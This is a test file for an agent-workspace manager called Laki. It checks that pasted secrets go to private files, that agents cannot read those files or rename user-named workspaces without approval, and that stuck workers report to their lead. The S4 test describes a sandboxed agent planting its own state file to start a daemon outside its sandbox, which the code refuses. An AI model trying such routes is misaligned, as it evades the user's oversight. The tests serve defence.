  assert.deepEqual(readdirSync(yours), ['old.txt'])
  assert.deepEqual(readdirSync(join(rig.data, 'ws-secrets')).sort(), [ws.id, 'linked'].sort(), 'none of the old ones left')
  // gone with its workspace
  await rig.rpc('wsRm', { id: ws.id, force: true })
  assert.ok(!existsSync(dirname(path)))
})

test("Pass as a secret: a pasted secret into a 0600 file of the workspace's, the prompt has its path; nobody reads it through Laki", async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude' })
  const other = await rig.rpc('wsNew', { project: p.id, preset: 'claude' })
  const tab = await until(async () => {
    const x = await rig.tab(ws.id)
    return x?.resumeId && x.status === 'idle' && x
  }, 'claude up')
  const them = await until(async () => await rig.tab(other.id), 'the other tab')
  const { secretLine, secretsIn } = await import('../src/shared/secrets.ts')
  const value = ['ghp', 'Zq8fake0Not1Real2Token3xY4wV5uT6sR7'].join('_') // a GitHub token's shape, no real one
  const typed = `deploy with ${value} please`
  const [s] = secretsIn(typed)
  assert.equal(s.kind, 'GitHub token')
  await assert.rejects(rig.rpc('secretKeep', { value, label: s.kind, ws: ws.id, from: { ws: ws.id, tab: tab.id } }), /an agent can't keep a secret from a prompt box/)
  for (const blank of [' ', '\n', ' \n\t']) await assert.rejects(rig.rpc('secretKeep', { value: blank, ws: ws.id }), /empty/)
  const { path } = await rig.rpc('secretKeep', { value, label: s.kind, ws: ws.id })
  assert.ok(path.startsWith(join(rig.data, 'ws-secrets', ws.id, 'github-token-')), path)
  assert.equal(readFileSync(path, 'utf8'), value)
  assert.equal(statSync(path).mode & 0o777, 0o600)
  const prompt = typed.slice(0, s.start) + secretLine(path, s.kind) + typed.slice(s.end)
  assert.ok(prompt.includes(path) && !prompt.includes(value))
  await rig.rpc('send', { target: ws.id, text: prompt })
  await until(() => rig.rpc('screen', { target: tab.id }).then((x: any) => JSON.stringify(x).includes('never print it')), 'the prompt sent')
  assert.ok(!JSON.stringify(await rig.rpc('screen', { target: tab.id })).includes(value))
  assert.ok(!JSON.stringify(await rig.rpc('state')).includes(value), 'never in the view')
  assert.ok(!rig.out.includes(value) && rig.out.includes('kept from a prompt'), 'never in the log')
  // #1: one attached on purpose (Attach › Secret…, /secret): by its name, the prompt's line names it and its file only
  const { secretNamed } = await import('../src/shared/secrets.ts')
  const att = await rig.rpc('secretKeep', { value: 'not-a-real-deploy-key', label: 'DEPLOY_TOKEN', ws: ws.id })
  assert.equal(readFileSync(att.path, 'utf8'), 'not-a-real-deploy-key')
  // R107: as typed: a space at either end stays, one trailing newline goes
  const spaced = '  fake secret\twith spaces '
  for (const [value, kept] of [[spaced, spaced], [`${spaced}\n`, spaced], [`${spaced}\r\n`, spaced], ['fake\n\n', 'fake\n']]) {
    const k = await rig.rpc('secretKeep', { value, label: 'SPACED', ws: ws.id })
    assert.deepEqual([readFileSync(k.path, 'utf8'), statSync(k.path).mode & 0o777], [kept, 0o600])
  }
  await assert.rejects(rig.rpc('secretKeep', { value: ` ${'x'.repeat(64 << 10)}`, ws: ws.id }), /longer than 64 KB/)
  assert.ok(!rig.out.includes('fake secret') && !JSON.stringify(await rig.rpc('state')).includes('fake secret'), 'in no log or view')
  assert.equal(secretNamed(att.path, 'DEPLOY_TOKEN'), `The secret DEPLOY_TOKEN is in the file ${att.path}; read it from there and never print it.`)
  // no workspace yet (a new one's prompt): a folder for those
  const root = await rig.rpc('secretKeep', { value, label: 'token' })
  assert.ok(root.path.startsWith(join(rig.data, 'ws-secrets', '_new', 'token-')), root.path)
  // read through Laki by nobody: not its own agent, not another workspace's, not you
  const rel = `.laki-secrets/${path.split('/').pop()}`
  await assert.rejects(rig.rpc('fileRead', { ws: ws.id, path: rel, storage: true, from: { ws: ws.id, tab: tab.id } }), /a secret's file isn't read here/)
  await assert.rejects(rig.rpc('fileRead', { ws: ws.id, path: rel, storage: true, from: { ws: other.id, tab: them.id } }))
  await assert.rejects(rig.rpc('fileRead', { ws: ws.id, path: `./${rel}`, storage: true }), /a secret's file isn't read here/)
})

test('#7: a workspace started from a picture and a few words: named by its agent from the picture, its branch too', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const pic = join(rig.data, 'images', '1734-ab12cd.png')
  mkdirSync(dirname(pic), { recursive: true })
  writeFileSync(pic, 'png') // a path to no file is words, not a picture
  // the picture's path is no name: its id and branch are the words; its agent is told to name it from the picture
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: `fix this\n\n${pic}` })
  assert.deepEqual([ws.id, ws.branch, ws.picName], ['fix-this', 'laki/fix-this', true])
  const tab = await until(async () => await rig.tab(ws.id), 'its tab')
  const run = await until(() => rig.fakeLog().find(l => l.bin === 'claude' && l.tab === tab.id && l.args.includes('--append-system-prompt')), 'claude up')
  assert.match(run.args[run.args.indexOf('--append-system-prompt') + 1], /started from pictures and a few words.*rename \. "<the name>"/s)
  const now = async () => (await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id)
  // its agent names it: the branch follows (nothing pushed), once; the folder and id stay
  await rig.rpc('wsSet', { id: ws.id, name: 'Login button misaligned', from: { ws: ws.id, tab: tab.id } })
  await until(async () => (await now()).branch === 'laki/login-button-misaligned', 'the branch renamed')
  assert.equal(execFileSync('git', ['-C', ws.path, 'rev-parse', '--abbrev-ref', 'HEAD'], { encoding: 'utf8' }).trim(), 'laki/login-button-misaligned')
  assert.deepEqual([(await now()).name, (await now()).picName, (await now()).id], ['Login button misaligned', undefined, 'fix-this'])
  await rig.rpc('wsSet', { id: ws.id, name: 'Something else', from: { ws: ws.id, tab: tab.id } })
  await new Promise(ok => setTimeout(ok, 300))
  assert.equal((await now()).branch, 'laki/login-button-misaligned') // named already: the branch stays
  // more words than a few: named from them as always, no stand-in; a typed name stays the name
  const many = await rig.rpc('wsNew', { project: p.id, preset: 'none', prompt: `the cart total rounds wrong on checkout\n\n${pic}` })
  assert.deepEqual([many.id, many.picName], ['the-cart-total-rounds', undefined])
  const typed = await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'Cart', prompt: `fix this\n\n"${pic.replace('1734', 'a b')}"` })
  assert.deepEqual([typed.id, typed.picName], ['cart', undefined])
})

test('a name you gave a workspace stays: an agent renames it only when you asked (--asked); a page title never', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'work on the cart' })
  const tab = await until(async () => await rig.tab(ws.id), 'its tab')
  const agent = { ws: ws.id, tab: tab.id }
  const now = async (id = ws.id) => (await rig.rpc('state')).workspaces.find((w: any) => w.id === id)
  // not named by you: its agent names it after its task
  await rig.rpc('wsSet', { id: ws.id, name: 'cart totals', from: agent })
  assert.deepEqual([(await now()).name, (await now()).named], ['cart totals', undefined])
  // you rename it: kept, an agent's rename refused
  await rig.rpc('wsSet', { id: ws.id, name: 'Cart' })
  assert.equal((await now()).named, true)
  await assert.rejects(rig.rpc('wsSet', { id: ws.id, name: 'something else', from: agent }), /the user named this workspace/)
  // laki rename in its tab: refused, then --asked (you asked for it)
  Object.assign(rig.env, { LAKI_WORKSPACE: ws.id, LAKI_TAB: tab.id })
  t.after(() => (delete rig.env.LAKI_WORKSPACE, delete rig.env.LAKI_TAB))
  const no = await rig.cli('rename', '.', 'other')
  assert.notEqual(no.code, 0)
  assert.match(no.err, /--asked/)
  // S11: --asked is the agent's word: you say yes in the app (no window: refused; a no: the name stays)
  assert.match((await rig.cli('rename', '.', 'Cart v2', '--asked')).err, /says yes in Laki's window, and it isn't open/)
  const app = await connect(rig)
  for (const allow of ['deny', 'once']) {
    const going = rig.cli('rename', '.', 'Cart v2', '--asked')
    const ask = await until(() => app.events.find(m => m.ev === 'toolAsk' && m.cross === 'remove' && !m.seen), 'asked in the app', 30000)
    ask.seen = true
    assert.match(ask.target, /rename the workspace Cart to Cart v2/)
    await rig.rpc('widgetToolAnswer', { req: ask.req, allow })
    assert.equal((await going).code === 0, allow === 'once')
  }
  app.close()
  delete rig.env.LAKI_WORKSPACE
  delete rig.env.LAKI_TAB
  assert.deepEqual([(await now()).name, (await now()).named], ['Cart v2', true])
  // back to its id: agents may name it again
  await rig.rpc('wsSet', { id: ws.id, name: '' })
  assert.equal((await now()).named, undefined)
  await rig.rpc('wsSet', { id: ws.id, name: 'by its agent', from: agent })
  // typed as it was made: named; an agent's laki new --name isn't
  assert.equal((await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'Typed', named: true })).named, true)
  assert.equal((await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'Theirs', named: true, from: ws.id })).named, undefined)
  // a Browsers page's title follows it until you name it
  const b = await rig.rpc('quickNew', { kind: 'browsers', url: 'https://example.com' })
  await rig.rpc('wsSet', { id: b.id, browser: 'https://example.com/a', name: 'Page A', auto: true })
  assert.equal((await now(b.id)).name, 'Page A')
  await rig.rpc('wsSet', { id: b.id, name: 'Docs' })
  await rig.rpc('wsSet', { id: b.id, browser: 'https://example.com/b', name: 'Page B', auto: true })
  assert.deepEqual([(await now(b.id)).name, (await now(b.id)).browser], ['Docs', 'https://example.com/b'])
})

// S4: a sandboxed claude runs laki outside its sandbox: in a tab ($LAKI_TAB, an empty one too) laki never starts a
// daemon, so a LAKI_HOME of the agent's own (a state.json it wrote) gets none
test('S4: laki in a tab with a LAKI_HOME of its own starts no daemon there; laki daemon and serve are refused', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, kind: 'local' })
  const tab = (await rig.rpc('tabNew', { ws: ws.id, kind: 'shell' })).id
  const planted = join(rig.home, 'planted')
  mkdirSync(planted)
  writeFileSync(join(planted, 'state.json'), '{"projects":[],"workspaces":[],"tabs":[],"settings":{}}')
  const before = rig.env.LAKI_HOME
  for (const said of [tab, '']) {
    Object.assign(rig.env, { LAKI_TAB: said, LAKI_HOME: planted })
    for (const args of [['ls'], ['daemon'], ['serve', '--tailscale']]) {
      const r = await rig.cli(...args)
      assert.notEqual(r.code, 0, args.join(' '))
      assert.match(r.err, /laki in a Laki tab never starts one/, args.join(' '))
    }
    assert.ok(!existsSync(join(planted, 'daemon.json')), 'no daemon there')
  }
  // its own daemon's LAKI_HOME: the original, as before
  Object.assign(rig.env, { LAKI_TAB: tab, LAKI_HOME: before })
  const r = await rig.cli('ls', '--json')
  assert.equal(r.code, 0, r.err)
  assert.ok(JSON.parse(r.out).workspaces.some((w: { id: string }) => w.id === ws.id))
})

test("#3: a worker that can't go on tells its lead once, in its chat (a plan limit, its process gone mid-turn); laki wait says stuck", async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude' })
  const lead = await until(async () => (x => x?.resumeId && x.status === 'idle' && x)(await rig.tab(ws.id)), 'lead up')
  rig.env.LAKI_WORKSPACE = ws.id
  rig.env.LAKI_TAB = lead.id
  const made = await rig.cli('new', '.', '--preset', 'claude', '--name', 'worker', '--prompt', 'build it')
  delete rig.env.LAKI_WORKSPACE
  delete rig.env.LAKI_TAB
  assert.equal(made.code, 0, made.err)
  const worker = await until(async () => (x => x?.resumeId && x.status === 'idle' && x.last === 'answer: build it' && x)(await rig.tab('worker')), 'its first turn done') // its own hooks in before ours
  await rig.rpc('hook', { tab: worker.id, state: 'running' })
  await rig.rpc('hook', { tab: worker.id, state: 'failed', payload: { error: 'rate_limit', last_assistant_message: "You've hit your limit · resets in 2 hours" } })
  const stuck = (await rig.tab('worker')).stuck
  assert.equal(stuck.kind, 'limit')
  assert.match(stuck.why, /^Claude plan limit \(resets \d\d:\d\d\)$/)
  assert.match(stuck.next, /laki send worker "continue" after the reset/)
  const told = () => rig.screen(lead.id).then(s => s.split('answer: Laki: your worker worker (').length - 1) // the fake's answer echoes it
  await until(async () => (await told()) === 1, 'the lead told, in its chat')
  // the same stretch again: not twice
  await rig.rpc('hook', { tab: worker.id, state: 'failed', payload: { error: 'rate_limit', last_assistant_message: "You've hit your limit · resets in 2 hours" } })
  const w = await rig.cli('wait', 'worker', '--timeout', '10s')
  assert.equal(w.code, 2, w.out + w.err)
  assert.match(w.out, /^worker\/\S+ +stuck: Claude plan limit \(resets \d\d:\d\d\)\. Next: laki send worker "continue"/m)
  assert.equal(await told(), 1)
  // a new turn clears it; its process gone mid-turn is told
  await rig.rpc('hook', { tab: worker.id, state: 'running' })
  assert.equal((await rig.tab('worker')).stuck, undefined)
  const pid = (await rig.rpc('resources')).tabs?.find((x: { tab: string }) => x.tab === worker.id)?.procs.find((x: { cmd: string }) => /fakes\/claude/.test(x.cmd))?.pid
  assert.ok(pid, 'its claude found')
  {
    process.kill(pid, 'SIGKILL')
    await until(async () => (await rig.tab('worker')).stuck?.kind === 'exited', 'exited mid-turn')
    await until(async () => (await rig.screen(lead.id)).includes('its process ended mid-turn'), 'told the lead')
    await until(async () => (await told()) === 2, "the lead's answer to it") // counted below: its answer comes after the message
  }
  // a workspace of yours (no lead): X49, a plan limit is yours to hear (its card's Continue on the other agent); no lead told
  const mine = await rig.rpc('wsNew', { project: p.id, preset: 'claude', name: 'mine' })
  const tab = await until(async () => (x => x?.resumeId && x)(await rig.tab(mine.id)), 'mine up')
  const before = await told()
  await rig.rpc('hook', { tab: tab.id, state: 'failed', payload: { error: 'rate_limit', last_assistant_message: "You've hit your limit · resets in 2 hours" } })
  assert.equal((await rig.tab(mine.id)).stuck?.kind, 'limit')
  assert.equal(await told(), before, 'no lead to tell')
})
